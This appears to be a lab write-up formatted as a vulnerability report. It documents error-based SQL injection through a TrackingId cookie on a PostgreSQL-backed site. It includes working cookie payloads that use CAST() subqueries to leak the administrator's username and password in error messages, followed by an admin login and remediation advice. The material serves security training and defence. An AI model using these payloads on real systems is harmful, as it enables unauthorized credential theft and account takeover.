# Visible Error-Based SQL Injection in `TrackingId` Cookie Leaks User Credentials

## Summary
An error-based SQL injection vulnerability exists in the `TrackingId` session cookie on the main application endpoint (`GET /`). Due to improper neutralization of user-supplied input combined with verbose PostgreSQL error handling enabled in production, an unauthenticated attacker can inject arbitrary SQL subqueries wrapped in type-conversion functions (`CAST()`) to leak sensitive database records—including the `administrator` username and plaintext password—directly through HTTP `500` error responses.

* **Vulnerability Class:** SQL Injection (Error-Based / In-Band)
* **CWE:** CWE-89 (Improper Neutralization of Special Elements used in an SQL Command)
* **OWASP Top 10:** A03:2021 – Injection
* **Affected Endpoint:** `GET /`
* **Affected Parameter:** `Cookie: TrackingId`
* **Backend Database:** PostgreSQL

---

## Steps to Reproduce

1. **Intercept Baseline Request:**
   Open the target application in Burp Suite's browser, capture the `GET /` request containing the `TrackingId` cookie in **Proxy > HTTP history**, and send it to **Repeater**.

2. **Confirm SQL Injection via Verbose Error:**
   Append a single quote (`'`) to the `TrackingId` value:
   ``` http
  
   Cookie: TrackingId=po5L0hdN225nGFYd'; session=<GtYQRszcoNTNq3AJta0K7sRVzU9oYjno>
   
Send the request. The server responds with HTTP/1.1 500 Internal Server Error and exposes the full backend SQL statement alongside an unterminated quoted string error.

1.  Verify Comment Syntax (--):
Append -- to comment out the remainder of the original query:
```
Cookie: TrackingId=po5L0hdN225nGFYd'--; session=<GtYQRszcoNTNq3AJta0K7sRVzU9oYjno>
```
The application returns HTTP/1.1 200 OK, confirming control over query termination.

2. Validate Boolean CAST() Condition & Bypass Cookie Truncation:
Because the application truncates long TrackingId cookie values (cutting off trailing -- comments if the original 16-character tracking ID is retained), remove the original tracking ID prefix and inject a boolean CAST() subquery:
```
Cookie: TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--; session=<GtYQRszcoNTNq3AJta0K7sRVzU9oYjno>
```
The database attempts to cast the string username value into an integer, fails, and leaks the first username inside the HTTP 500 error body:
```
ERROR: invalid input syntax for type integer: "administrator"
```
3. Exfiltrate Administrator Password:
Replace username with password in the CAST() subquery:
```
Cookie: TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--; session=<GtYQRszcoNTNq3AJta0K7sRVzU9oYjno>
```
The server returns HTTP/1.1 500 Internal Server Error containing the leaked password:
```
ERROR: invalid input syntax for type integer: "<4dfqkhgtdcxg9tw9cned>"
```
4. Authenticate as Administrator:
Navigate to /login (My account), submit administrator along with the extracted password, and confirm full administrative access.

## Expected vs. Actual Behavior
. Expected Behavior: The application should treat the TrackingId cookie strictly as a parameterized string literal and display a generic error page without exposing internal SQL syntax or database exception details.

. Actual Behavior: Single quotes break out of the SQL string literal context, and verbose PostgreSQL type-conversion errors reflect sensitive query output (username and password values) directly in the HTTP response.

## Proof of Concept (Screenshots)
screenshots/lab13-01-verbose-error.png – Injecting ' into TrackingId triggers an HTTP 500 response exposing the raw SQL query.
![Verbose SQL Error Response](../screenshots/sqli-13-verbose-error.png)
screenshots/lab13-02-comment-bypass.png – Appending -- restores HTTP 200 OK.
![Comment Syntax Verification](../screenshots/sqli-13-comment-bypass.png)
screenshots/lab13-03-username-leak.png – Removing the cookie prefix and injecting CAST((SELECT username FROM users LIMIT 1) AS int) leaks "administrator".
![Administrator Username Leaked via CAST Error](../screenshots/sqli-13-username-leak.png)
screenshots/lab13-04-password-leak.png – Querying password leaks the administrator's password via integer syntax error.
![Administrator Password Leaked via CAST Error](../screenshots/sqli-13-password-leak.png)
screenshots/lab13-05-solved.png – Successful login as administrator solving the lab.
![Lab 13 Solved](../screenshots/sqli-13-solved.png)

## Impact
An unauthenticated remote attacker can extract arbitrary records from any accessible table in the PostgreSQL database—including administrative credentials, session tokens, and user PII—leading to complete administrative account takeover and full compromise of application data.

## Remediation
Use Parameterized Queries (Prepared Statements): Bind the TrackingId cookie value as a parameter rather than concatenating it directly into the SQL query string.

Disable Verbose Database Errors in Production: Configure the web framework and PostgreSQL error handler to return generic 500 error pages to clients while logging detailed stack traces strictly on the server side.

